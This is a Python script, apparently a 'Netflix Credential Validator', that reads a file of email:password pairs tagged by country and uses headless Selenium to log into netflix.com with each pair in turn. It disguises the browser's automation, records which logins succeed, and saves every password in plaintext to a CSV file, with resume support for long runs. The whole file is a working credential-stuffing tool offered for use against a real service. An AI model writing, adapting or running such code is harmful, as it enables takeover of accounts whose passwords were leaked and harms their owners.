#!/usr/bin/env python3
"""
Netflix Account Credential Validator
Validates Netflix account credentials by attempting login
"""

import re
import time
import csv
import subprocess
import json
import os
import signal
import sys
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional, Tuple
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.common.exceptions import TimeoutException, NoSuchElementException
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service


class NetflixCredentialValidator:
    def __init__(self, headless=True, delay_between_checks=1, state_file='validation_state.json'):
        self.headless = headless
        self.delay_between_checks = delay_between_checks
        self.results = []
        self.driver = None
        self.state_file = state_file
        
    def get_available_countries(self, file_path: str) -> List[str]:
        """
        Extract unique countries from the credentials file
        
        Args:
            file_path: Path to the credentials file
            
        Returns:
            List of unique country names
        """
        countries = set()
        
        with open(file_path, 'r', encoding='utf-8') as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                
                country_match = re.search(r'Country\s*=\s*([^|]+)', line)
                if country_match:
                    country = country_match.group(1).strip()
                    countries.add(country)
        
        return sorted(list(countries))
    
    def parse_credentials(self, file_path: str, country_filter: Optional[str] = None) -> List[Tuple[str, str]]:
        """
        Parse credentials file and extract email:password pairs
        
        Args:
            file_path: Path to the credentials file
            country_filter: Optional country name to filter by (e.g., "France 🇫🇷")
            
        Returns:
            List of (email, password) tuples
        """
        credentials = []
        
        print(f"[INFO] Parsing credentials from {file_path}...")
        if country_filter:
            print(f"[INFO] Filtering by country: {country_filter}")
        
        with open(file_path, 'r', encoding='utf-8') as f:
            for line_num, line in enumerate(f, 1):
                line = line.strip()
                if not line:
                    continue
                
                if country_filter:
                    country_match = re.search(r'Country\s*=\s*([^|]+)', line)
                    if not country_match or country_match.group(1).strip() != country_filter:
                        continue
                
                match = re.match(r'^([^:]+):([^\|]+)', line)
                if match:
                    email = match.group(1).strip()
                    password = match.group(2).strip()
                    credentials.append((email, password))
                else:
                    print(f"[WARNING] Line {line_num}: Could not parse credentials")
        
        print(f"[INFO] Found {len(credentials)} credentials to validate")
        return credentials
    
    def create_driver(self):
        """Create and configure Chrome WebDriver"""
        chrome_options = Options()
        
        if self.headless:
            chrome_options.add_argument('--headless=new')
        
        chrome_options.add_argument('--disable-gpu')
        chrome_options.add_argument('--no-sandbox')
        chrome_options.add_argument('--disable-dev-shm-usage')
        chrome_options.add_argument('--disable-blink-features=AutomationControlled')
        chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
        chrome_options.add_experimental_option('useAutomationExtension', False)
        chrome_options.add_argument('--window-size=1920,1080')
        chrome_options.add_argument('user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36')
        
        chromium_path = subprocess.run(['which', 'chromium'], capture_output=True, text=True).stdout.strip()
        chromedriver_path = subprocess.run(['which', 'chromedriver'], capture_output=True, text=True).stdout.strip()
        
        if chromium_path:
            chrome_options.binary_location = chromium_path
        
        if chromedriver_path:
            service = Service(chromedriver_path)
        else:
            service = Service()
        
        driver = webdriver.Chrome(service=service, options=chrome_options)
        
        return driver
    
    def validate_credential(self, email: str, password: str) -> Dict:
        """
        Validate a single Netflix credential
        
        Args:
            email: Netflix account email
            password: Netflix account password
            
        Returns:
            Dictionary with validation results
        """
        driver = None
        result = {
            'email': email,
            'password': password,
            'valid': False,
            'status': 'unknown',
            'message': '',
            'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        }
        
        try:
            driver = self.create_driver()
            driver.get('https://www.netflix.com/login')
            
            wait = WebDriverWait(driver, 15)
            
            time.sleep(2)
            
            email_field = None
            email_selectors = [
                (By.NAME, 'userLoginId'),
                (By.ID, 'id_userLoginId'),
            ]
            
            for selector_type, selector_value in email_selectors:
                try:
                    email_field = wait.until(
                        EC.presence_of_element_located((selector_type, selector_value))
                    )
                    wait.until(EC.element_to_be_clickable((selector_type, selector_value)))
                    break
                except:
                    continue
            
            if not email_field:
                result['status'] = 'error'
                result['message'] = 'Could not find email field'
                return result
            
            driver.execute_script("arguments[0].scrollIntoView(true);", email_field)
            time.sleep(0.5)
            
            try:
                driver.execute_script("arguments[0].value = '';", email_field)
                driver.execute_script("arguments[0].value = arguments[1];", email_field, email)
            except Exception as e:
                try:
                    email_field.clear()
                    email_field.send_keys(email)
                except:
                    result['status'] = 'error'
                    result['message'] = f'Could not enter email: {str(e)}'
                    return result
            
            time.sleep(1)
            
            password_field = None
            password_selectors = [
                (By.NAME, 'password'),
                (By.ID, 'id_password'),
            ]
            
            for selector_type, selector_value in password_selectors:
                try:
                    password_field = wait.until(
                        EC.presence_of_element_located((selector_type, selector_value))
                    )
                    wait.until(EC.element_to_be_clickable((selector_type, selector_value)))
                    break
                except:
                    time.sleep(0.5)
                    continue
            
            if not password_field:
                result['status'] = 'error'
                result['message'] = 'Could not find password field'
                return result
            
            driver.execute_script("arguments[0].scrollIntoView(true);", password_field)
            time.sleep(0.5)
            
            try:
                driver.execute_script("arguments[0].value = '';", password_field)
                driver.execute_script("arguments[0].value = arguments[1];", password_field, password)
            except Exception as e:
                try:
                    password_field.clear()
                    password_field.send_keys(password)
                except:
                    result['status'] = 'error'
                    result['message'] = f'Could not enter password: {str(e)}'
                    return result
            
            time.sleep(1)
            
            submit_button = None
            submit_selectors = [
                (By.CSS_SELECTOR, 'button[data-uia="login-submit-button"]'),
                (By.CSS_SELECTOR, 'button[type="submit"]'),
                (By.XPATH, '//button[@type="submit"]'),
                (By.CLASS_NAME, 'login-button')
            ]
            
            for selector_type, selector_value in submit_selectors:
                try:
                    submit_button = driver.find_element(selector_type, selector_value)
                    break
                except:
                    continue
            
            if not submit_button:
                result['status'] = 'error'
                result['message'] = 'Could not find submit button'
                return result
            
            submit_button.click()
            
            try:
                wait.until(
                    lambda d: '/browse' in d.current_url or 
                    len(d.find_elements(By.CSS_SELECTOR, '[data-uia="error-message-container"]')) > 0 or
                    len(d.find_elements(By.CLASS_NAME, 'ui-message-contents')) > 0
                )
            except TimeoutException:
                pass
            
            current_url = driver.current_url
            
            if '/browse' in current_url:
                result['valid'] = True
                result['status'] = 'success'
                result['message'] = 'Login successful - Valid credentials'
            else:
                try:
                    error_element = driver.find_element(By.CSS_SELECTOR, '[data-uia="error-message-container"]')
                    error_text = error_element.text.lower()
                    result['status'] = 'invalid'
                    result['message'] = error_text
                except:
                    try:
                        error_element = driver.find_element(By.CLASS_NAME, 'ui-message-contents')
                        error_text = error_element.text
                        result['status'] = 'invalid'
                        result['message'] = error_text
                    except:
                        page_source = driver.page_source.lower()
                        if 'incorrect' in page_source or 'password' in page_source:
                            result['status'] = 'invalid'
                            result['message'] = 'Invalid credentials - Login failed'
                        else:
                            result['status'] = 'unknown'
                            result['message'] = f'Login failed - Current URL: {current_url}'
            
        except TimeoutException:
            result['status'] = 'timeout'
            result['message'] = 'Timeout waiting for page elements'
        except Exception as e:
            result['status'] = 'error'
            result['message'] = f'Error: {str(e)}'
        finally:
            if driver:
                try:
                    driver.quit()
                except:
                    pass
        
        return result
    
    def cleanup(self):
        """Close the browser driver"""
        if self.driver:
            try:
                self.driver.quit()
            except:
                pass
            self.driver = None
    
    def validate_all(self, credentials: List[Tuple[str, str]], start_index=0, max_accounts: Optional[int] = None,
                     credentials_file: str = '', country_filter: Optional[str] = None, 
                     processed_emails: Optional[set] = None, output_file='validation_results.csv') -> List[Dict]:
        """
        Validate multiple credentials with checkpointing for resume support
        
        Args:
            credentials: List of (email, password) tuples
            start_index: Index to start validation from (useful for resuming)
            max_accounts: Maximum number of accounts to check (None for all)
            credentials_file: Path to credentials file (for state saving)
            country_filter: Country filter applied (for state saving)
            processed_emails: Set of already processed emails to skip
            output_file: CSV file for saving results
            
        Returns:
            List of validation results
        """
        if processed_emails is None:
            processed_emails = set()
        
        total = len(credentials)
        if max_accounts is not None:
            if max_accounts <= 0:
                print("[WARNING] max_accounts must be positive. No accounts will be validated.")
                return self.results
            total = min(start_index + max_accounts, total)
        
        print(f"\n[INFO] Starting validation of {total - start_index} accounts...")
        print(f"[INFO] Delay between checks: {self.delay_between_checks} seconds")
        print(f"[INFO] Incremental CSV: {output_file}")
        print("=" * 80)
        
        for idx in range(start_index, total):
            email, password = credentials[idx]
            
            if email in processed_emails:
                print(f"\n[{idx + 1}/{total}] Skipping already processed: {email}")
                continue
            
            print(f"\n[{idx + 1}/{total}] Validating: {email}")
            
            result = self.validate_credential(email, password)
            self.results.append(result)
            
            self.append_result_to_csv(result, output_file)
            
            processed_emails.add(email)
            
            if credentials_file:
                self.save_state(idx, credentials_file, country_filter, total, 'batch', processed_emails)
            
            status_symbol = "✓" if result['valid'] else "✗"
            print(f"  {status_symbol} Status: {result['status']}")
            print(f"  Message: {result['message']}")
            print(f"  [Checkpoint saved]")
            
            if idx < total - 1:
                print(f"  Waiting {self.delay_between_checks} seconds before next check...")
                time.sleep(self.delay_between_checks)
        
        return self.results
    
    def save_state(self, current_index: int, credentials_file: str, country_filter: Optional[str], 
                   total_count: int, mode: str, processed_emails: set):
        """Save current validation state for resume functionality"""
        state = {
            'mode': mode,
            'credentials_file': credentials_file,
            'country_filter': country_filter,
            'total_count': total_count,
            'last_completed_index': current_index,
            'timestamp': datetime.now().isoformat(),
            'processed_emails': list(processed_emails),
            'pid': os.getpid()
        }
        
        temp_file = f"{self.state_file}.tmp"
        with open(temp_file, 'w', encoding='utf-8') as f:
            json.dump(state, f, indent=2)
        
        os.replace(temp_file, self.state_file)
    
    def load_state(self) -> Optional[Dict]:
        """Load saved state if it exists"""
        if not os.path.exists(self.state_file):
            return None
        
        try:
            with open(self.state_file, 'r', encoding='utf-8') as f:
                state = json.load(f)
            return state
        except Exception as e:
            print(f"[WARNING] Could not load state file: {e}")
            return None
    
    def clear_state(self):
        """Clear saved state file"""
        if os.path.exists(self.state_file):
            os.remove(self.state_file)
            print("[INFO] State file cleared")
    
    def load_processed_emails_from_csv(self, output_file='validation_results.csv') -> set:
        """Load already processed emails from CSV to prevent duplicates on resume"""
        processed = set()
        if os.path.exists(output_file):
            try:
                with open(output_file, 'r', encoding='utf-8') as f:
                    reader = csv.DictReader(f)
                    for row in reader:
                        if 'email' in row:
                            processed.add(row['email'])
                print(f"[INFO] Loaded {len(processed)} emails from existing CSV")
            except Exception as e:
                print(f"[WARNING] Could not load CSV: {e}")
        return processed
    
    def append_result_to_csv(self, result: Dict, output_file='validation_results.csv'):
        """Append a single result to CSV file incrementally"""
        file_exists = os.path.exists(output_file)
        
        with open(output_file, 'a', newline='', encoding='utf-8') as f:
            writer = csv.DictWriter(f, fieldnames=['email', 'password', 'valid', 'status', 'message', 'timestamp'])
            if not file_exists:
                writer.writeheader()
            writer.writerow(result)
    
    def save_results(self, output_file='validation_results.csv'):
        """Save validation results to CSV file"""
        if not self.results:
            print("[WARNING] No results to save")
            return
        
        print(f"\n[INFO] Saving results to {output_file}...")
        
        with open(output_file, 'w', newline='', encoding='utf-8') as f:
            writer = csv.DictWriter(f, fieldnames=['email', 'password', 'valid', 'status', 'message', 'timestamp'])
            writer.writeheader()
            writer.writerows(self.results)
        
        print(f"[SUCCESS] Results saved to {output_file}")
    
    def print_summary(self):
        """Print summary of validation results"""
        if not self.results:
            print("[WARNING] No results to summarize")
            return
        
        total = len(self.results)
        valid = sum(1 for r in self.results if r['valid'])
        invalid = sum(1 for r in self.results if r['status'] == 'invalid')
        errors = sum(1 for r in self.results if r['status'] in ['error', 'timeout', 'unknown'])
        
        print("\n" + "=" * 80)
        print("VALIDATION SUMMARY")
        print("=" * 80)
        print(f"Total Accounts Checked: {total}")
        print(f"Valid Credentials:      {valid} ({valid/total*100:.1f}%)")
        print(f"Invalid Credentials:    {invalid} ({invalid/total*100:.1f}%)")
        print(f"Errors/Unknown:         {errors} ({errors/total*100:.1f}%)")
        print("=" * 80)
        
        if valid > 0:
            print("\nVALID ACCOUNTS:")
            print("-" * 80)
            for r in self.results:
                if r['valid']:
                    print(f"  ✓ {r['email']}")
        
        if invalid > 0:
            print("\nINVALID ACCOUNTS:")
            print("-" * 80)
            for r in self.results:
                if r['status'] == 'invalid':
                    print(f"  ✗ {r['email']}")


def signal_handler(signum, frame):
    """Handle graceful shutdown on SIGINT/SIGTERM"""
    print("\n\n[INFO] Received shutdown signal. State has been saved.")
    print("[INFO] You can resume later by running the program again.")
    sys.exit(0)


def main():
    """Main function with resume support and custom file paths"""
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    
    print("\n" + "=" * 80)
    print("NETFLIX CREDENTIAL VALIDATOR")
    print("=" * 80)
    
    validator = NetflixCredentialValidator(headless=True, delay_between_checks=1)
    
    saved_state = validator.load_state()
    resume = False
    start_index = 0
    processed_emails = set()
    
    if saved_state:
        print(f"\n[INFO] Found previous session from {saved_state['timestamp']}")
        print(f"[INFO] File: {saved_state['credentials_file']}")
        print(f"[INFO] Last completed: {saved_state['last_completed_index']} / {saved_state['total_count']}")
        resume_choice = input("\nResume previous session? (y/n): ").strip().lower()
        
        if resume_choice == 'y':
            resume = True
            start_index = saved_state['last_completed_index'] + 1
            
            csv_emails = validator.load_processed_emails_from_csv('validation_results.csv')
            state_emails = set(saved_state.get('processed_emails', []))
            processed_emails = csv_emails.union(state_emails)
            
            print(f"[INFO] Resuming from index {start_index}")
            print(f"[INFO] Merged {len(csv_emails)} CSV emails + {len(state_emails)} state emails = {len(processed_emails)} total processed")
    
    if not resume:
        print("\nChoose validation mode:")
        print("  1. Check a single specific account (enter email/password manually)")
        print("  2. Check from credentials file")
        
        mode = input("\nEnter your choice (1 or 2): ").strip()
        
        if mode == '1':
            validator.clear_state()
            
            print("\n" + "=" * 80)
            print("SINGLE ACCOUNT VALIDATION")
            print("=" * 80)
            
            email = input("\nEnter Netflix email: ").strip()
            password = input("Enter Netflix password: ").strip()
            
            if not email or not password:
                print("[ERROR] Email and password cannot be empty")
                return
            
            print(f"\n[INFO] Validating account: {email}")
            print("=" * 80)
            
            result = validator.validate_credential(email, password)
            validator.results.append(result)
            
            status_symbol = "✓" if result['valid'] else "✗"
            print(f"\n{status_symbol} Status: {result['status']}")
            print(f"Message: {result['message']}")
            
            validator.print_summary()
            validator.save_results('validation_results.csv')
            validator.clear_state()
            print("\n[INFO] Validation complete!")
            return
            
        elif mode != '2':
            print("[ERROR] Invalid choice. Please enter 1 or 2.")
            return
    
    print("\n" + "=" * 80)
    print("BATCH FILE VALIDATION")
    print("=" * 80)
    
    if resume:
        credentials_file = saved_state['credentials_file']
        selected_country = saved_state.get('country_filter')
        
        if not Path(credentials_file).exists():
            print(f"[ERROR] Saved credentials file not found: {credentials_file}")
            print("[INFO] Please start a new session")
            validator.clear_state()
            return
    else:
        default_file = 'attached_assets/NetflixAccounts_1762711137241.txt'
        print(f"\n[INFO] Default credentials file: {default_file}")
        file_choice = input("Use default file? (y/n): ").strip().lower()
        
        if file_choice == 'y':
            credentials_file = default_file
        else:
            credentials_file = input("Enter path to credentials file: ").strip()
        
        if not Path(credentials_file).exists():
            print(f"[ERROR] Credentials file not found: {credentials_file}")
            return
        
        print("\n[INFO] Detecting available countries...")
        countries = validator.get_available_countries(credentials_file)
        
        if not countries:
            print("[ERROR] No countries found in credentials file")
            return
        
        print(f"\n[INFO] Found {len(countries)} countries with accounts:")
        for idx, country in enumerate(countries, 1):
            print(f"  {idx}. {country}")
        
        print("\nSelect a country to check:")
        country_input = input("Enter country number, country name, or 'all' for all countries: ").strip()
        
        selected_country = None
        if country_input.lower() != 'all':
            try:
                country_idx = int(country_input)
                if 1 <= country_idx <= len(countries):
                    selected_country = countries[country_idx - 1]
                else:
                    print(f"[ERROR] Invalid country number. Using 'all' countries.")
            except ValueError:
                for country in countries:
                    if country_input.lower() in country.lower():
                        selected_country = country
                        break
                if not selected_country:
                    print(f"[ERROR] Country '{country_input}' not found. Using 'all' countries.")
    
    credentials = validator.parse_credentials(credentials_file, country_filter=selected_country)
    
    if not credentials:
        print(f"[ERROR] No credentials found for selected country")
        return
    
    print(f"\n[INFO] Total credentials found: {len(credentials)}")
    
    if not resume:
        user_input = input("\nHow many accounts would you like to check? (Enter number or 'all'): ").strip()
        
        if user_input.lower() == 'all':
            max_accounts = None
        else:
            try:
                max_accounts = int(user_input)
            except ValueError:
                print("[ERROR] Invalid input. Using default: 10 accounts")
                max_accounts = 10
    else:
        max_accounts = None
    
    validator.validate_all(
        credentials, 
        start_index=start_index, 
        max_accounts=max_accounts,
        credentials_file=credentials_file,
        country_filter=selected_country,
        processed_emails=processed_emails,
        output_file='validation_results.csv'
    )
    
    validator.print_summary()
    validator.clear_state()
    
    print("\n[INFO] Validation complete!")


if __name__ == '__main__':
    main()
